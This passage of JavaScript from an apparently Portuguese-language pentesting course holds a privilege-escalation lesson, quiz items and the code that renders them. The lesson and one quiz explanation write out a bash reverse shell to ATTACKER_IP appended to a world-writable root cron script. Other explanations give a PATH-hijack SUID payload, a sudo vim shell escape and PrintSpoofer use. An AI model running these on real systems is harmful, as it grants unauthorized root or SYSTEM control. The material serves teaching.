  <div class="code-block"><span class="cmd">cat /etc/crontab</span>
<span class="output">* * * * * root /opt/cleanup.sh</span>

<span class="cmd">ls -la /opt/cleanup.sh</span>
<span class="output">-rwxrwxrwx 1 root root  /opt/cleanup.sh  ← world-writable!</span>

<span class="comment"># Adicionar reverse shell ao script</span>
<span class="cmd">echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' >> /opt/cleanup.sh</span>
<span class="comment"># Listener na máquina atacante:</span>
<span class="cmd">nc -lvnp 4444</span>
<span class="comment"># Aguardar 1 minuto → shell como root!</span>

<span class="comment"># pspy — monitorar processos em tempo real (sem root)</span>
<span class="cmd">./pspy64  ← vê todos os processos, incluindo cron root</span></div>

  <h3 class="study-h3">🪟 Windows PrivEsc — Potato Attacks</h3>
  <div class="code-block"><span class="cmd">whoami /priv</span>
<span class="output">SeImpersonatePrivilege    Enabled  ← VULNERÁVEL!</span>

<span class="comment"># PrintSpoofer (Windows 10 / Server 2019)</span>
<span class="cmd">PrintSpoofer.exe -i -c "cmd /c whoami"</span>
<span class="output">NT AUTHORITY\SYSTEM</span>

<span class="comment"># WinPEAS — enumeração automática</span>
<span class="cmd">.\winPEASany.exe</span>
<span class="comment"># Saída colorida: vermelho = crítico, amarelo = interessante</span></div>
</div>`,

    exercises: [
      { id: 'priv_q1', type: 'quiz',
        question: '"sudo -l" mostra que você pode executar /usr/bin/vim como root. Como fazer PrivEsc?',
        options: [
          'sudo vim --become-root',
          'sudo vim -c \':!/bin/bash\'',
          'sudo vim /etc/shadow',
          'sudo vim --privilege-escalate'
        ],
        answer: 1,
        explanation: 'sudo vim -c \':\\!/bin/bash\' abre bash como root dentro do vim. Alternativa: abrir vim (sudo vim), digitar :set shell=/bin/bash, depois :shell. Consulte gtfobins.github.io para cada binário específico.'
      },
      { id: 'priv_q2', type: 'fill',
        question: 'Qual script da família PEASS-ng automatiza enumeração de PrivEsc no Linux?',
        answer: 'LinPEAS',
        explanation: 'LinPEAS (Linux Privilege Escalation Awesome Script) enumera: SUID/SGID, sudo, cron jobs, paths, capabilities, configs inseguras, CVEs do kernel, credenciais em arquivos. Download: github.com/carlospolop/PEASS-ng'
      },
      { id: 'priv_q3', type: 'quiz',
        question: 'O que é PATH Hijacking em Linux PrivEsc?',
        options: [
          'Modificar o arquivo /etc/hosts para redirecionar domínios',
          'Script root chama binário sem caminho absoluto (ex: "backup"); inserir executável malicioso com esse nome em diretório prioritário no $PATH',
          'Alterar variáveis de kernel via /proc',
          'Explorar vulnerabilidade no serviço de DNS local'
        ],
        answer: 1,
        explanation: 'Ex: script root executa "tar cf backup.tar /data". Adicione /tmp ao início do PATH: export PATH=/tmp:$PATH. Crie /tmp/tar com payload (chmod +s /bin/bash). Quando root rodar o script, /tmp/tar executa como root!'
      },
      { id: 'priv_q4', type: 'quiz',
        question: 'Qual privilégio Windows é explorado por Potato attacks (PrintSpoofer, JuicyPotato)?',
        options: ['SeDebugPrivilege', 'SeImpersonatePrivilege', 'SeChangeNotifyPrivilege', 'SeRestorePrivilege'],
        answer: 1,
        explanation: 'SeImpersonatePrivilege permite impersonar tokens de outros processos. Comum em contas de serviço (IIS, SQL Server). Potato attacks: forçam SYSTEM a se autenticar, capturam o token e impersonam → SYSTEM.'
      },
      { id: 'priv_q5', type: 'quiz',
        question: 'Um cron job root executa /opt/backup.sh com permissão 777. Qual é a consequência?',
        options: [
          'Nenhuma — cron jobs são sempre isolados',
          'Qualquer usuário pode modificar o script, e ele executará como root no próximo ciclo',
          'Apenas o dono do arquivo pode modificá-lo mesmo com 777',
          'O cron job para de funcionar com permissão 777'
        ],
        answer: 1,
        explanation: '777 = rwxrwxrwx = world-writable. Qualquer usuário modifica /opt/backup.sh. Inserir reverse shell: echo \'bash -i >& /dev/tcp/IP/4444 0>&1\' >> /opt/backup.sh. No próximo minuto: shell como root!'
      },
      { id: 'priv_q6', type: 'fill',
        question: 'Qual ferramenta permite monitorar processos em tempo real sem precisar de root (útil para detectar cron jobs)?',
        answer: 'pspy',
        explanation: 'pspy (github.com/DominicBreuker/pspy): monitora processos Linux sem precisar de root via /proc. Mostra em tempo real quando root executa scripts via cron — revela paths de scripts, argumentos e timing.'
      }
    ]
  }
};

// ══════════════════════════════════════════════
// ENGINE DE EXERCÍCIOS
// ══════════════════════════════════════════════
function buildExerciseHTML(key) {
  const content = MODULE_CONTENT[key];
  if (!content || !content.exercises || content.exercises.length === 0)
    return '<div class="alert-box alert-info">📝 Exercícios em elaboração para este módulo.</div>';

  const stored = JSON.parse(localStorage.getItem('ex_' + key) || '{}');
  const total = content.exercises.length;
  const score = content.exercises.filter(ex => {
    const a = stored[ex.id];
    if (a === undefined) return false;
    return ex.type === 'fill'
      ? String(a).toLowerCase().trim().includes(ex.answer.toLowerCase().trim().split(' ')[0])
      : a === ex.answer;
  }).length;

  let html = '<div class="exercise-wrap">';
  html += `<div class="ex-score-bar">
    <span class="ex-score-label">Pontuação:</span>
    <span class="ex-score" id="exscore-${key}">${score}</span>
    <span class="ex-total">/${total} corretas</span>
    <div class="ex-score-pct" style="background:${score===total?'var(--green)':score>total/2?'var(--yellow)':'var(--red)'}; width:${Math.round(score/total*100)}%; height:4px; border-radius:2px; margin-top:6px;"></div>
    <button class="ex-reset-btn" onclick="resetExercises('${key}')">↺ Tentar Novamente</button>
  </div>`;

  content.exercises.forEach((ex, idx) => {
    const ans = stored[ex.id];
    const answered = ans !== undefined;
    const isCorrect = answered && (ex.type === 'fill'
      ? String(ans).toLowerCase().trim().includes(ex.answer.toLowerCase().trim().split(' ')[0])
      : ans === ex.answer);

    html += `<div class="ex-card ${answered ? (isCorrect ? 'ex-correct' : 'ex-wrong') : ''}" id="excard-${ex.id}">
      <div class="ex-num">Questão ${idx + 1} <span class="ex-type-badge">${ex.type === 'quiz' ? 'Múltipla Escolha' : 'Resposta Aberta'}</span>
        ${answered ? `<span class="ex-status-icon">${isCorrect ? '✓' : '✗'}</span>` : ''}
      </div>
      <div class="ex-question">${ex.question}</div>`;

    if (ex.type === 'quiz') {
      html += '<div class="ex-options">';
      ex.options.forEach((opt, i) => {
        let cls = 'ex-opt';
        if (answered) {
          if (i === ex.answer) cls += ' ex-opt-correct';
          else if (ans === i && ans !== ex.answer) cls += ' ex-opt-wrong';
        }
        html += `<div class="${cls}" ${!answered ? `onclick="answerQuiz('${key}','${ex.id}',${i},${ex.answer})"` : ''}>
          <span class="ex-opt-letter">${String.fromCharCode(65+i)}</span>${opt}</div>`;
      });
      html += '</div>';
    } else {
      html += `<div class="ex-fill-wrap">
        <input type="text" class="ex-fill-input" id="fill-${ex.id}"
          value="${answered ? String(ans) : ''}" placeholder="Digite sua resposta e pressione Enter..."
          ${answered ? 'disabled' : `onkeydown="if(event.key==='Enter')answerFill('${key}','${ex.id}','${ex.answer.replace(/'/g,"\\'")}')"`} />
        ${!answered ? `<button class="ex-submit-btn" onclick="answerFill('${key}','${ex.id}','${ex.answer.replace(/'/g,"\\'")}')">Verificar ↵</button>` : ''}
      </div>`;
    }

    if (answered) {
      html += `<div class="ex-explanation ${isCorrect ? 'ex-exp-correct' : 'ex-exp-wrong'}">
        <strong>${isCorrect ? '✓ Correto!' : '✗ Incorreto.'}</strong> ${ex.explanation}
      </div>`;
    }
    html += '</div>';
  });

  html += '</div>';
  return html;
}

function answerQuiz(moduleKey, exId, chosen, correct) {
  const stored = JSON.parse(localStorage.getItem('ex_' + moduleKey) || '{}');
  if (stored[exId] !== undefined) return;
  stored[exId] = chosen;
  localStorage.setItem('ex_' + moduleKey, JSON.stringify(stored));
  const panel = document.getElementById('tab-' + moduleKey + '-exercises');
  if (panel) panel.innerHTML = buildExerciseHTML(moduleKey);
}
window.answerQuiz = answerQuiz;

function answerFill(moduleKey, exId, correct) {
  const input = document.getElementById('fill-' + exId);
  if (!input) return;
  const stored = JSON.parse(localStorage.getItem('ex_' + moduleKey) || '{}');
  if (stored[exId] !== undefined) return;
  stored[exId] = input.value;
  localStorage.setItem('ex_' + moduleKey, JSON.stringify(stored));
  const panel = document.getElementById('tab-' + moduleKey + '-exercises');
  if (panel) panel.innerHTML = buildExerciseHTML(moduleKey);
}
window.answerFill = answerFill;

function resetExercises(moduleKey) {
  localStorage.removeItem('ex_' + moduleKey);
  const panel = document.getElementById('tab-' + moduleKey + '-exercises');
  if (panel) panel.innerHTML = buildExerciseHTML(moduleKey);
}
window.resetExercises = resetExercises;

function buildStudyHTML(key) {
  const content = MODULE_CONTENT[key];
  if (!content || !content.study)
    return '<div class="alert-box alert-info">📖 Conteúdo em elaboração para este módulo.</div>';
  return content.study;
}

window.MODULE_CONTENT = MODULE_CONTENT;
window.buildExerciseHTML = buildExerciseHTML;
window.buildStudyHTML = buildStudyHTML;
